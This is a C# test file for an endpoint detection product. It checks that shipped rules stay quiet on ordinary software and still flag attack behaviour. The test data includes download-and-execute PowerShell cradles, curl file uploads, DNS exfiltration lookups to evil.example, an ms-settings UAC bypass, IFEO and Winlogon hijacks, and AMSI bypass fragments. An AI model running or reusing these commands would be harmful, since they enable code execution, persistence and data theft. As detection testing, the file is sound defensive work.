using BruceEDR.Core;
using BruceEDR.Detection;
using BruceEDR.Security;
using Xunit;
using static BruceEDR.Tests.FirstInstallScoreTests;

namespace BruceEDR.Tests;

/// <summary>
/// The shipped packs on a live-shaped engine: ordinary work that must stay below the warn line, and beside each kind the attack
/// the same rule must still report. A rule that is made quieter is only right when both halves hold.
/// </summary>
[Collection(ReplayAloneCollection.Name)]
public sealed class ShippedRulePrecisionTests
{
    private const int P = 1000;
    private const string Sys = @"C:\Windows\System32\";
    private const string Ps = Sys + @"WindowsPowerShell\v1.0\powershell.exe";
    private const string Alex = @"C:\Users\alex";
    private const string Temp = Alex + @"\AppData\Local\Temp\";
    private const string Sid = "S-1-5-21-1111111111-2222222222-3333333333-1001";
    private const string Ifeo = @"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options";
    private const string Winlogon = @"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon";
    private const string PolicyRun = @"\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run";
    private const string AppCert = @"HKLM\SYSTEM\ControlSet001\Control\Session Manager\AppCertDlls";
    private const string Wallet = Alex + @"\AppData\Local\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn\000003.log";
    private const string MsSettings = @"HKCU\Software\Classes\ms-settings\shell\open\command";
    private const string B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA";
    private const string Url = "https://files.example/a";

    private static Sim Live(string name, string image, ImageStanding standing, string cmd, bool trusted = false)
    {
        var s = new Sim(Neutral);
        s.StartLive(900, 800, "cmd.exe", Sys + "cmd.exe", SignedAdmin("Microsoft Windows", Sys + "cmd.exe"), "cmd.exe", trusted: true);
        s.StartLive(P, 900, name, image, standing, cmd, trusted: trusted);
        return s;
    }

    private static Sim Ms(string name, string cmd, string? image = null)
    {
        image ??= name == "powershell.exe" ? Ps : name == "wmic.exe" ? Sys + @"wbem\wmic.exe" : name == "explorer.exe" ? @"C:\Windows\explorer.exe" : Sys + name;
        return Live(name, image, SignedAdmin("Microsoft Windows", image), cmd, trusted: true);
    }

    private static Sim Installed(string image, string publisher, string? cmd = null)
        => Live(Path.GetFileName(image), image, SignedAdmin(publisher, image), cmd ?? Path.GetFileName(image));

    private static Sim Dropped(string name = "upd.exe", string? cmd = null) => Live(name, Temp + name, Unsigned(false, Temp + name), cmd ?? name);

    private static Sim Script(params string[] texts)
    {
        var s = Ms("powershell.exe", "powershell.exe");
        foreach (string t in texts) s.Script(P, t);
        return s;
    }

    private static Sim Reads(Sim s, params string[] paths) { foreach (string p in paths) s.File(P, p); return s; }
    private static Sim Looks(Sim s, params string[] names) { foreach (string n in names) s.Dns(P, n); return s; }
    private static Sim Connects(Sim s, int port, params string[] ips) { foreach (string ip in ips) s.Net(P, ip, port); return s; }
    private static Sim Writes(Sim s, string key, string value, string detail = "set-value") { s.RegLive(P, Path.GetFileNameWithoutExtension(s.Names[P]), key, value, detail); return s; }

    private static int Points(Sim s, string rule) => s.Engine.SnapshotOne(P)?.ReasonLog.Where(r => r.RuleId == rule).Sum(r => r.Points) ?? 0;
    private static string Told(Sim s) => string.Join("; ", s.Engine.SnapshotOne(P)?.ReasonLog.Select(r => r.Points + " " + r.RuleId) ?? Array.Empty<string>());

    /// <summary>No verdict at all, and nothing from the named rule: the sentence it would have said is not true of this work.</summary>
    private static void Quiet(string rule, params (string What, Sim S)[] rows)
        => Assert.Empty(rows.Where(r => r.S.Verdicts.Any(v => v.Snapshot.Pid == P) || Points(r.S, rule) != 0).Select(r => $"{r.What}: {Told(r.S)}"));

    /// <summary>The rule may count, but the program stays below the warn line.</summary>
    private static void BelowWarn(params (string What, Sim S)[] rows)
        => Assert.Empty(rows.Where(r => r.S.Verdicts.Any(v => v.Snapshot.Pid == P)).Select(r => $"{r.What}: {Told(r.S)}"));

    private static void Reported(string rule, params (string What, Sim S)[] rows)
        => Assert.Empty(rows.Where(r => Points(r.S, rule) <= 0).Select(r => $"{r.What}: {Told(r.S)}"));

    private static (string, Sim)[] Commands(string program, params string[] cmds) => cmds.Select(c => (c, Ms(program, c))).ToArray();
    private static (string, Sim)[] Scripts(params string[] texts) => texts.Select(t => (t, Script(t))).ToArray();

    // ------------------------------------------------------------------ names, addresses and ports

    [Fact]
    public void Vendor_names_with_a_hex_label_are_not_dns_exfiltration()
    {
        const string outlook = @"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE", kubectl = @"C:\Tools\kubectl.exe";
        Quiet("dns-hex-chunk-exfiltration",
            ("Outlook", Looks(Live("OUTLOOK.EXE", outlook, SignedAdmin("Microsoft Corporation", outlook), "OUTLOOK.EXE", trusted: true),
                "37cfd84ce79ef6104c98e018ae6abd10.nrb.footprintdns.com", "47cfd84ce79ef6104c98e018ae6abd11.nrb.footprintdns.com", "57cfd84ce79ef6104c98e018ae6abd12.nrb.footprintdns.com")),
            ("AWS CLI to an R2 bucket", Looks(Reads(Installed(@"C:\Program Files\Amazon\AWSCLIV2\aws.exe", "Amazon Web Services, Inc."), Alex + @"\.aws\credentials"),
                "dd20bb891979d25aebc8bec07b2b3bbc.r2.cloudflarestorage.com")),
            ("kubectl to EKS", Looks(Reads(Live("kubectl.exe", kubectl, Unsigned(true, kubectl), "kubectl get pods"), Alex + @"\.kube\config"),
                "9f86d081884c7d659a2feaa0c55ad015.gr7.us-east-1.eks.amazonaws.com")));

        var tunnel = Looks(Dropped(), "4d5a90000300000004000000ffff0000b8000000.a1.evil.example", "5d5a90000300000004000000ffff0000b8000000.a1.evil.example",
            "6d5a90000300000004000000ffff0000b8000000.a1.evil.example");
        Assert.Contains(tunnel.Verdicts, v => v.Snapshot.Pid == P && v.Verdict == Verdict.Quarantine);
        Reported("dns-hex-chunk-exfiltration", ("a look-alike", Looks(Dropped(), "4d5a90000300000004000000ffff0000b8000000.r2-cloudflarestorage.com.evil.example")));
    }

    [Fact]
    public void One_kind_of_weak_evidence_repeated_does_not_add_up_to_a_containment()
    {
        const string java = Alex + @"\AppData\Roaming\PrismLauncher\java\bin\javaw.exe";
        BelowWarn(
            ("a game with three dynamic-DNS servers", Looks(Live("javaw.exe", java, SignedUser("Eclipse.org Foundation, Inc.", java), "javaw.exe"), "survival.ddns.net", "mc-friends.duckdns.org", "skyblock.hopto.org")),
            ("PowerShell mails through three addresses", Connects(Ms("powershell.exe", @"powershell.exe -File C:\Scripts\n.ps1"), 587, "52.96.108.34", "40.99.10.2", "52.98.168.178")),
            ("PowerShell tests port 3389 on three servers", Connects(Ms("powershell.exe", @"powershell.exe -File C:\Scripts\n.ps1"), 3389, "203.0.113.20", "203.0.113.21", "203.0.113.22")),
            ("two notices to Slack", Script("Invoke-RestMethod -Method Post -Uri https://hooks.slack.com/services/T0/B0/x -Body 'start'", "Invoke-RestMethod -Method Post -Uri https://hooks.slack.com/services/T0/B0/x -Body 'done'")),
            ("the clipboard three times", Script("Get-Clipboard | ConvertFrom-Json", "$x = Get-Clipboard", "Get-Clipboard | sls foo")),
            ("base64 in three modules", Script("function Get-A { [Convert]::FromBase64String($args[0]) }", "function Get-B { [Convert]::FromBase64String($args[0]) }", "function Get-C { [Convert]::FromBase64String($args[0]) }")));

        Reported("dns-dynamic-dns-provider", ("a dropped program", Looks(Dropped(), "c2.duckdns.org")));
        Reported("lolbin-nonstandard-port", ("PowerShell on 4433", Connects(Ms("powershell.exe", "powershell.exe -File a.ps1"), 4433, "203.0.113.9")));
        Reported("exfil-over-smtp-from-script-host", ("rundll32 on 587", Connects(Ms("rundll32.exe", @"rundll32.exe C:\x\a.dll,Run"), 587, "203.0.113.9")),
            ("msbuild on 25", Connects(Ms("msbuild.exe", "msbuild.exe a.proj"), 25, "203.0.113.9")));
        Reported("exfil-over-ftp-from-script-host", ("mshta on 21", Connects(Ms("mshta.exe", "mshta.exe a.hta"), 21, "203.0.113.9")));
    }

    [Fact]
    public void A_download_from_a_private_address_is_not_a_bare_public_address()
    {
        Sim GitCurl(string cmd) { const string c = @"C:\Program Files\Git\mingw64\bin\curl.exe"; return Live("curl.exe", c, Unsigned(true, c), cmd); }
        Quiet("url-with-bare-ip-literal",
            ("curl from the LAN into Temp", GitCurl("curl -o " + Temp + "agent.zip http://192.168.1.10:8081/agent.zip")),
            ("loopback", GitCurl("curl http://127.0.0.1:9200")), ("172.20", GitCurl("curl \"http://172.20.0.4/health\"")));
        Reported("url-with-bare-ip-literal",
            ("public", GitCurl("curl http://203.0.113.5/x")), ("172.32 is public", GitCurl("curl http://172.32.0.4/x")),
            ("a private address as the user name", GitCurl("curl http://10.0.0.1@203.0.113.5/x")), ("the same with a port", GitCurl("curl http://10.0.0.1:80@203.0.113.5/x")),
            ("a name that begins like one", GitCurl("curl http://10.0.0.1.evil.example/x")), ("a private and a public one", GitCurl("curl http://10.0.0.1/a http://203.0.113.5/x")));
    }

    // ------------------------------------------------------------------ files and stores

    [Fact]
    public void Programs_that_read_or_write_their_own_kind_of_file_are_left_out_and_impostors_are_not()
    {
        const string key = Alex + @"\.ssh\id_ed25519", git = @"C:\Program Files\Git\usr\bin\ssh.exe", onD = @"D:\Program Files\Git\usr\bin\ssh.exe";
        BelowWarn(("Git's ssh to a home server", Looks(Reads(Live("ssh.exe", git, Unsigned(true, git), "ssh pi@myhome.duckdns.org"), key), "myhome.duckdns.org")),
            ("Windows' ssh to a home server", Looks(Reads(Ms("ssh.exe", "ssh pi@myhome.duckdns.org", Sys + @"OpenSSH\ssh.exe"), key), "myhome.duckdns.org")));
        Reported("credential-file-on-disk", ("an ssh.exe in Temp", Reads(Dropped("ssh.exe"), key)), ("PowerShell", Reads(Ms("powershell.exe", "powershell.exe"), key)),
            ("the same path on a drive anyone can write", Reads(Live("ssh.exe", onD, Unsigned(false, onD), "ssh x"), key)));

        const string chrome = @"C:\Program Files\Google\Chrome\Application\chrome.exe";
        Quiet("crypto-wallet-file-access", ("Chrome's own wallet extension", Reads(Installed(chrome, "Google LLC"), Wallet)));
        Reported("crypto-wallet-file-access", ("a stealer", Reads(Dropped(), Wallet)), ("a stealer called chrome.exe", Reads(Dropped("chrome.exe"), Wallet)));

        const string protect = Alex + @"\AppData\Roaming\Microsoft\Protect\", entra = protect + @"S-1-12-1-1234567890-1234567890-1234567890-1234567890\k";
        Quiet("dpapi-master-key-access", ("Explorer", Reads(Ms("explorer.exe", "explorer.exe"), protect + Sid + @"\k")));
        Reported("dpapi-master-key-access", ("an Entra ID account's key", Reads(Dropped(), entra)), ("explorer.exe in Temp", Reads(Dropped("explorer.exe"), protect + Sid + @"\k")));
    }

    [Fact]
    public void A_mail_program_that_opens_attachments_has_not_collected_and_staged_them()
    {
        Sim Attachments(Sim s)
        {
            s.File(P, Temp + @"pid-1000\invoice.pdf", "create"); s.Tick(3);
            s.File(P, Temp + @"pid-1000\photos.zip", "create"); s.Tick(3);
            s.Net(P, "142.251.2.108", 993); s.Net(P, "142.251.2.109", 465);
            return s;
        }
        Quiet("bulk-document-copy-to-staging", ("Thunderbird", Attachments(Installed(@"C:\Program Files\Mozilla Thunderbird\thunderbird.exe", "Mozilla Corporation"))));
        Reported("builtin-exfil-chain", ("a dropped program doing the same", Attachments(Dropped())));
    }

    [Fact]
    public void The_staging_rules_leave_out_programs_and_not_their_names()
    {
        const string bulk = "bulk-document-copy-to-staging", staged = "archive-staged-in-temp";
        Sim Writes3(Sim s, string file) { s.File(P, Temp + file, "create"); return s; }
        Sim Doc(Sim s) => Writes3(s, @"x\report.docx");
        Sim Zip(Sim s) => Writes3(s, @"x\data.xz");   // the built-in check does not know this extension, so the rule stands alone
        Sim PerUser(string image, string publisher) => Live(Path.GetFileName(image), image, SignedUser(publisher, image), "x");
        const string office = @"C:\Program Files\Microsoft Office\root\Office16\", local = Alex + @"\AppData\Local\";

        Quiet(bulk, ("Word", Doc(Installed(office + "WINWORD.EXE", "Microsoft Corporation"))),
            ("Word whose signature could not be read", Doc(Live("WINWORD.EXE", office + "WINWORD.EXE", Unsigned(true, office + "WINWORD.EXE"), "x"))),
            ("Office on another drive", Doc(PerUser(@"D:\Office\EXCEL.EXE", "Microsoft Corporation"))),
            ("Chrome for one user", Doc(PerUser(local + @"Google\Chrome\Application\chrome.exe", "Google LLC"))),
            ("the print spooler", Doc(Ms("spoolsv.exe", "spoolsv.exe"))), ("msiexec", Doc(Ms("msiexec.exe", "msiexec.exe /V"))),
            ("Notepad", Doc(Ms("notepad.exe", "notepad.exe"))));
        Reported(bulk, ("winword.exe in Temp", Doc(Dropped("winword.exe"))), ("chrome.exe in Temp", Doc(Dropped("chrome.exe"))),
            ("spoolsv.exe in Temp", Doc(Dropped("spoolsv.exe"))), ("any other program", Doc(Dropped())));

        Quiet(staged, ("msiexec", Zip(Ms("msiexec.exe", "msiexec.exe /V"))), ("a signed setup.exe", Zip(PerUser(Alex + @"\Downloads\setup.exe", "Vendor Ltd"))),
            ("Chrome for one user", Zip(PerUser(local + @"Google\Chrome\Application\chrome.exe", "Google LLC"))),
            ("a backup client", Zip(Installed(@"C:\Program Files\Vendor\backup.exe", "Vendor Ltd"))));
        Reported(staged, ("msiexec.exe in Temp", Zip(Dropped("msiexec.exe"))), ("setup.exe nobody signed", Zip(Dropped("setup.exe"))));

        // An unsigned installer that unpacks cabinets counts as before: the rule and the built-in check are one observation.
        var setup = Dropped("setup.exe");
        for (int i = 0; i < 4; i++) setup.File(P, Temp + $@"is-1.tmp\data{i}.cab", "create");
        Assert.Equal(30, setup.Score(P));
        BelowWarn(("an unsigned setup.exe", setup));
    }

    // ------------------------------------------------------------------ a browser started for remote control

    [Fact]
    public void A_browser_opened_for_remote_control_on_the_real_profile_counts_and_test_tools_do_not()
    {
        const string any = "browser-debugging-on-real-profile", user = "browser-debugging-from-user-folder";
        const string chrome = @"C:\Program Files\Google\Chrome\Application\chrome.exe", exe = "\"" + chrome + "\" ", local = Alex + @"\AppData\Local\";
        const string port = "--remote-debugging-port=9222", real = local + @"Google\Chrome\User Data", node = Alex + @"\AppData\Roaming\nvm\v20\node.exe";
        Sim From(string parent, ImageStanding standing, string args, string name = "chrome.exe", string image = chrome)
        {
            var s = new Sim(Neutral);
            s.StartLive(900, 800, Path.GetFileName(parent), parent, standing, "x");
            s.StartLive(P, 900, name, image, SignedAdmin("Google LLC", image), exe + args);
            return s;
        }
        ImageStanding Ok(string p) => SignedAdmin("Vendor Ltd", p);
        Sim Tool(string parent, string args) => From(parent, Unsigned(false, parent), args);
        const string driver = Alex + @"\work\node_modules\bin\chromedriver.exe", drop = Temp + "x.exe", cypress = local + @"Cypress\Cache\13.0\Cypress\Cypress.exe";
        const string explorer = @"C:\Windows\explorer.exe", code = local + @"Programs\Microsoft VS Code\Code.exe", cmd = Sys + "cmd.exe";

        var quiet = new (string What, Sim S)[]
        {
            ("Selenium", Tool(driver, port + $" --user-data-dir=\"{Temp}scoped_dir123_456\"")),
            ("Playwright", Tool(node, $"--remote-debugging-pipe --user-data-dir={Temp}playwright_chromiumdev_profile-a1")),
            ("Puppeteer", Tool(node, $"--remote-debugging-port=0 --load-extension={Alex}\\ext --user-data-dir={Temp}puppeteer_dev_chrome_profile-a1")),
            ("Cypress", Tool(cypress, $"--load-extension=C:\\e \"--user-data-dir={Alex}\\AppData\\Roaming\\Cypress\\cy\\production\\browsers\\chrome-stable\\interactive\" {port}")),
            ("VS Code", From(code, SignedUser("Microsoft Corporation", code), $"{port} --user-data-dir={Alex}\\AppData\\Roaming\\Code\\User\\workspaceStorage\\a\\ms-vscode.js-debug\\.profile")),
            ("VS Code on the real profile", From(code, SignedUser("Microsoft Corporation", code), port)),
            ("Visual Studio", From(@"C:\Program Files\Microsoft Visual Studio\devenv.exe", Ok(@"C:\Program Files\Microsoft Visual Studio\devenv.exe"), $"{port} --user-data-dir=\"{local}Microsoft\\VisualStudio\\17.0_a\\WebTools\\x\"")),
            ("a shortcut", From(explorer, SignedAdmin("Microsoft Windows", explorer), port)),
            ("the browser itself", From(chrome, Ok(chrome), port)),
            ("a child of the browser", Tool(drop, "--type=renderer " + port)),
            ("an ordinary start", Tool(drop, "https://example.com/?q=--remote-debugging-port")),
            // Seen with Chrome 159: headless without a profile makes Temp\HeadlessChrome<number>, whatever the switch says and also when the
            // profile named is empty, and never opens the person's own.
            ("headless", Tool(drop, port + " --headless=new about:blank")), ("headless first", Tool(drop, "--headless " + port)), ("headless last", Tool(drop, port + " --headless")),
            ("headless=true", Tool(drop, port + " --headless=true")), ("headless=\"new\"", Tool(drop, port + " --headless=\"new\" about:blank")), ("quoted headless", Tool(drop, port + " \"--headless=new\"")),
            ("headless with an empty profile", Tool(drop, port + " --headless --user-data-dir= about:blank")),
            ("a profile with a space", Tool(drop, port + " --user-data-dir=\"C:\\a b\\p\"")), ("a profile quoted whole", Tool(drop, port + " \"--user-data-dir=C:\\a b\\p\" https://a.example//x/../y")),
            ("a short Temp path", Tool(drop, port + @" --user-data-dir=C:\Users\ALEXAN~1\AppData\Local\Temp\scoped_dir1")), ("a profile with slashes", Tool(drop, port + " --user-data-dir=C:/tmp/p")),
            ("a profile below the root", Tool(drop, port + " --user-data-dir=/tmp/p")),
            ("an address like a switch", Tool(drop, "https://example.com/remote-debugging-port=1")),
        };
        foreach (string rule in new[] { any, user }) Quiet(rule, quiet);

        // Something to add to other evidence.
        foreach (var (what, sim) in new[] { ("a terminal", Tool(cmd, port)), ("node for one user", Tool(node, port)),
                                            ("a driver told to use the real profile, installed", From(@"C:\Tools\d.exe", Unsigned(false, @"C:\Tools\d.exe"), $"{port} --user-data-dir=\"{real}\"")) })
        {
            Assert.True(Points(sim, any) == 25 && Points(sim, user) == 0, what + ": " + Told(sim));
            Assert.DoesNotContain(sim.Verdicts, v => v.Snapshot.Pid == P);
        }

        // A warning.
        foreach (var (what, sim) in new[] { ("no profile named", Tool(drop, port)), ("a pipe", Tool(drop, "--remote-debugging-pipe")),
            // Chrome on Windows takes a switch with one dash or a slash too, an empty profile is no profile, and what an address or a quoted word says is no switch.
            ("one dash", Tool(drop, "-remote-debugging-port=9222")), ("a slash", Tool(drop, "/remote-debugging-port=9222")), ("an empty profile", Tool(drop, port + " --user-data-dir=")),
            ("an empty quoted profile", Tool(drop, port + " --user-data-dir=\"\"")), ("a profile in an address", Tool(drop, port + " https://a.example/#--user-data-dir=C:\\x")),
            ("headless after the switches end", Tool(drop, port + " -- --headless")), ("headless inside a quoted word", Tool(drop, port + " --user-agent=\"a --headless b\"")),
            ("the end of the switches in quotes", Tool(drop, port + " \"--\" --headless")), ("all one argument", Tool(drop, port + " --single-argument --headless")),
            ("an escaped quote", Tool(drop, port + " --user-agent=\"a\\\" --headless b\"")), ("a child's switch in a quoted word", Tool(drop, port + " --user-agent=\"--type=a\"")),
            ("a child's switch after the end", Tool(drop, port + " -- --type=a")), ("two profiles", Tool(drop, port + $" --user-data-dir=C:\\x \"--user-data-dir={real}\"")),
            // Chrome does not read this switch with one dash: it opens the person's profile. The other spellings are all the same folder to Windows.
            ("a profile with one dash", Tool(drop, port + " -user-data-dir=C:\\x")), ("the real one with one dash", Tool(drop, port + $" -user-data-dir=\"{real}\"")),
            ("a dot at the end", Tool(drop, port + $" --user-data-dir=\"{real}.\"")), ("the same folder", Tool(drop, port + $" --user-data-dir=\"{real}\\.\"")),
            ("up and down again", Tool(drop, port + $" --user-data-dir=\"{local}Google\\Chrome\\Application\\..\\User Data\"")), ("a short name", Tool(drop, port + $" --user-data-dir={local}Google\\Chrome\\USERDA~1")),
            ("a short vendor name", Tool(drop, port + $" --user-data-dir={local}BRAVES~1\\BRAVE-~1\\USERDA~1")), ("two separators", Tool(drop, port + $" --user-data-dir=\"{local}Google\\Chrome\\\\User Data\"")),
            ("the long form", Tool(drop, port + $" --user-data-dir=\"\\\\?\\{real}\"")), ("the old name of AppData", Tool(drop, port + $" --user-data-dir=\"{Alex}\\Local Settings\\Google\\Chrome\\User Data\"")),
            ("a short name of the old one", Tool(drop, port + $" --user-data-dir={Alex}\\LOCALS~1\\Google\\Chrome\\USERDA~1")), ("a stream of a folder", Tool(drop, port + $" --user-data-dir={Alex}\\AppData::$INDEX_ALLOCATION\\Local\\x")),
            // Windows splits these otherwise than they look.
            ("headless in one word with another", Tool(drop, port + " \"--headless x\"")), ("an empty quoted start", Tool(drop, port + " \"\"-- --headless")), ("the end in pieces", Tool(drop, port + " -\"-\" --headless")),
            ("one argument in pieces", Tool(drop, port + " --single-\"argument\" --headless")), ("a space that is none", Tool(drop, port + " --user-agent=a\u00a0--headless")),
            ("a second profile in pieces", Tool(drop, port + $" --user-data-dir=C:\\x --user-\"data-dir={real}\"")), ("the port in pieces", Tool(drop, "--remote-debugg\"ing\"-port=9222")),
            ("a relative folder", Tool(drop, port + " --user-data-dir=\"User Data\"")), ("a value in pieces", Tool(drop, port + $" --user-data-dir=\"{local}Google\\Chrome\\User \"Data")),
            ("headless on the real one, spelled otherwise", Tool(drop, port + $" --headless --user-data-dir=\"{real}\\.\"")),
            ("headless on the real profile", Tool(drop, $"{port} --headless=new --user-data-dir=\"{real}\"")),
            ("an extension", Tool(drop, $"--load-extension={Temp}e")),
            ("the real profile named", Tool(drop, $"{port} --user-data-dir=\"{real}\"")), ("quoted whole", Tool(drop, $"\"--user-data-dir={real}\" {port}")),
            ("Edge's", Tool(drop, $"--user-data-dir=\"{local}Microsoft\\Edge\\User Data\\\" {port}")), ("a node.exe in Temp", Tool(Temp + "node.exe", port)),
            ("Opera's", Tool(drop, $"--user-data-dir=\"{Alex}\\AppData\\Roaming\\Opera Software\\Opera Stable\" {port}")) })
        {
            Assert.True(Points(sim, any) == 25 && Points(sim, user) == 25, what + ": " + Told(sim));
            Assert.Contains(sim.Verdicts, v => v.Snapshot.Pid == P && v.Verdict == Verdict.Warn);
            Assert.DoesNotContain(sim.Verdicts, v => v.Verdict == Verdict.Quarantine);
        }
    }

    // ------------------------------------------------------------------ registry

    [Fact]
    public void Removing_a_hijack_is_not_setting_one()
    {
        Quiet("ifeo-debugger-write", ("no debugger set", Writes(Ms("reg.exe", "reg.exe query x"), Ifeo + @"\sethc.exe", "Debugger", "create-key")));
        Assert.Equal(0, Points(Writes(Ms("reg.exe", "reg.exe delete x /f"), Ifeo + @"\sethc.exe", "Debugger", "delete-value"), "ifeo-debugger-write"));
        Quiet("winlogon-hook-write", ("Shell removed", Writes(Ms("reg.exe", "reg.exe delete x /f"), Winlogon, "Shell", "delete-value")));
        Quiet("appinit-dll-write", ("AppCertDlls value removed", Writes(Ms("reg.exe", "reg.exe delete x /f"), AppCert, "Upd", "delete-value")));
        Quiet("uac-bypass-auto-elevate-hijack", Commands("reg.exe", "reg.exe query " + MsSettings, "reg delete " + MsSettings + " /f", "\"C:\\Windows\\System32\\reg.exe\" query " + MsSettings));

        Reported("ifeo-debugger-write", ("debugger set", Writes(Ms("reg.exe", "reg.exe add x"), Ifeo + @"\sethc.exe", "Debugger")));
        Reported("winlogon-hook-write", ("Userinit set", Writes(Dropped(), Winlogon, "Userinit")));
        Reported("uac-bypass-auto-elevate-hijack", Commands("reg.exe", "reg.exe add " + MsSettings + " /ve /d cmd.exe /f", "\"C:\\reg query\\reg.exe\" add " + MsSettings + " /ve /d cmd.exe /f"));
        Reported("uac-bypass-auto-elevate-hijack", Commands("cmd.exe", "reg query /c reg add " + MsSettings + " /ve /d cmd.exe /f"));
    }

    [Fact]
    public void AppCertDlls_and_the_policy_run_key_are_autostart_places_too()
    {
        Reported("appinit-dll-write", ("AppCertDlls, any value name", Writes(Dropped(), AppCert, "Updater")),
            ("AppInit_DLLs", Writes(Dropped(), @"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows", "AppInit_DLLs")));

        var user = Writes(Dropped(), @"HKU\" + Sid + PolicyRun, "1");
        Assert.Equal(25, Points(user, "run-key-write"));            // the same as the Run key itself
        Reported("run-key-write-from-lolbin", ("reg.exe", Writes(Ms("reg.exe", "reg.exe add x"), @"HKLM" + PolicyRun, "1")));
        Reported("run-key-write", ("svchost.exe in Temp", Writes(Dropped("svchost.exe"), @"HKLM" + PolicyRun, "1")));

        var policy = new Sim(Neutral);
        policy.Start(700, 600, "services.exe", Sys + "services.exe", SignedAdmin("Microsoft Windows", Sys + "services.exe"), trusted: true, serviceAccount: true);
        policy.StartLive(P, 700, "svchost.exe", Sys + "svchost.exe", SignedAdmin("Microsoft Windows", Sys + "svchost.exe"), "svchost.exe -k netsvcs -p -s gpsvc", trusted: true, serviceAccount: true);
        policy.RegLive(P, "svchost", @"HKLM" + PolicyRun, "1");
        Assert.Equal(0, policy.Score(P));
    }

    // ------------------------------------------------------------------ command lines

    [Fact]
    public void PowerShell_switches_in_every_spelling_it_accepts()
    {
        Reported("powershell-encoded-command", Commands("powershell.exe", $"powershell.exe -nop -w hidden -enc \"{B64}\"", $"powershell.exe \"-enc\" {B64}", $"powershell.exe --enc {B64}",
            $"powershell.exe \u2015enc {B64}", $"powershell.exe -ec {B64}", $"powershell.exe -e {B64}", $"powershell.exe -EncodedCommand:{B64}"));
        Reported("powershell-stealth-flags", Commands("powershell.exe", "powershell.exe -win hidden -File a.ps1", "powershell.exe -w h -File a.ps1", "powershell.exe -WindowStyle \"Hidden\" -File a.ps1",
            "powershell.exe -exe bypass -File a.ps1", "powershell.exe -ExecutionPolicy \"Bypass\" -File a.ps1"));
        Quiet("powershell-encoded-command", Commands("powershell.exe", "powershell.exe -Command \"Get-Item x -ea SilentlyContinue\"", "powershell.exe -c \"gci -ErrorAction SilentlyContinue\""));
        Quiet("powershell-stealth-flags", Commands("powershell.exe", @"powershell.exe -ExecutionPolicy RemoteSigned -File C:\Scripts\backup.ps1", @"powershell.exe -File C:\Scripts\r.ps1 -Width 120 -Week 1 -End 20261231"));
    }

    [Fact]
    public void The_short_names_of_a_download_cradle_count_like_the_long_ones()
    {
        Reported("powershell-download-cradle", Scripts($"irm {Url} | iex", $"iwr {Url} -useb | iex", $"iex (iwr {Url} -UseBasicParsing).Content", $"curl {Url} -useb | iex", $"iex (irm {Url})", $"$x = irm {Url}; iex $x"));
        Reported("powershell-download-cradle", Commands("powershell.exe", $"powershell.exe -c \"curl {Url} -useb | iex\"", $"powershell.exe -c \"wget {Url} -useb | iex\"", $"powershell.exe -c \"iwr {Url}.exe -OutFile a.exe; saps a.exe\""));
        Quiet("powershell-download-cradle", Scripts("irm https://api.github.com/repos/x/y/releases/latest | Select-Object tag_name", "oh-my-posh init pwsh | Invoke-Expression",
            "function ip { irm https://ip.example/json }\nInvoke-Expression (&starship init powershell)", "iwr https://files.example/a.zip -OutFile a.zip; Expand-Archive a.zip C:\\build"));
        Quiet("powershell-download-cradle", Commands("powershell.exe", "powershell.exe -c \"curl https://localhost:8443/health\""));
    }

    [Fact]
    public void Both_public_amsi_bypasses_are_named()
    {
        Reported("amsi-bypass-attempt", Scripts("$a=[Ref].Assembly.GetTypes();Foreach($b in $a) {if ($b.Name -like '*iUtils') {$c=$b}}", "[Ref].Assembly.GetType('System.Management.Automation.X')"));
        Quiet("amsi-bypass-attempt", Scripts("[ref]$errors = $null; [System.Management.Automation.Language.Parser]::ParseFile($p, [ref]$null, [ref]$errors)"));
    }

    [Fact]
    public void An_ordinal_export_is_seen_when_the_path_is_quoted_or_the_file_is_not_called_dll()
    {
        Reported("rundll32-suspicious-invocation", Commands("rundll32.exe", @"rundll32.exe C:\ProgramData\x.dll,#1", "rundll32.exe \"C:\\ProgramData\\x.dll\",#1",
            "\"C:\\Windows\\System32\\rundll32.exe\" \"C:\\Users\\alex smith\\AppData\\Local\\Temp\\x.dll\", #1", @"rundll32.exe C:\ProgramData\x.dat,#1"));
        Quiet("rundll32-suspicious-invocation", Commands("rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL desk.cpl,,@0", "rundll32.exe printui.dll,PrintUIEntry /ga /n\"\\\\srv\\HP,#3\"",
            "rundll32.exe \"C:\\Program Files\\Vendor\\tray.dll\",Start"));
    }

    [Fact]
    public void Curl_and_wget_switches_are_read_in_a_group()
    {
        string file = Temp + "x.exe";
        Reported("download-utility-to-user-writable-path", Commands("curl.exe", $"curl.exe -Lo {file} {Url}", $"curl.exe -sSLo {file} {Url}", $"curl.exe -fsSLo \"{file}\" {Url}", $"curl.exe -o{file} {Url}",
            $"curl.exe -o {file} {Url}", $"curl.exe --output {file} {Url}"));
        Reported("download-utility-to-user-writable-path", ("wget -qO", Dropped("wget.exe", $"wget.exe -qO {file} {Url}")));
        Quiet("download-utility-to-user-writable-path", Commands("curl.exe", $"curl.exe -XPOST https://localhost:9200/_bulk --data {Temp}q.json", @"curl.exe -fsSL https://files.example/x.sh -o C:\build\x.sh"));

        Reported("http-post-file-upload-from-lolbin", Commands("curl.exe", $"curl.exe -sF \"file=@C:\\d.zip\" {Url}", $"curl.exe -sT C:\\d.zip {Url}", $"curl.exe -T C:\\d.zip {Url}", $"curl.exe --data-binary \"@C:\\d.zip\" {Url}"));
        Quiet("http-post-file-upload-from-lolbin", Commands("curl.exe", "curl.exe -XPOST https://localhost:9200/_search -H \"X-T: F T\"", $"curl.exe -sSf {Url}"));
    }

    [Fact]
    public void A_post_is_an_upload_only_when_a_file_is_sent()
    {
        Quiet("http-post-file-upload-from-lolbin", Scripts("Invoke-RestMethod -Method Post -Uri https://hooks.slack.com/services/T0/B0/x -Body ($msg | ConvertTo-Json)",
            "Invoke-RestMethod -Method Post -Uri https://tickets.example/api/v1 -Body ($t | ConvertTo-Json)", "Invoke-WebRequest https://files.example/a.zip -OutFile a.zip; [IO.File]::OpenRead('a.zip')"));
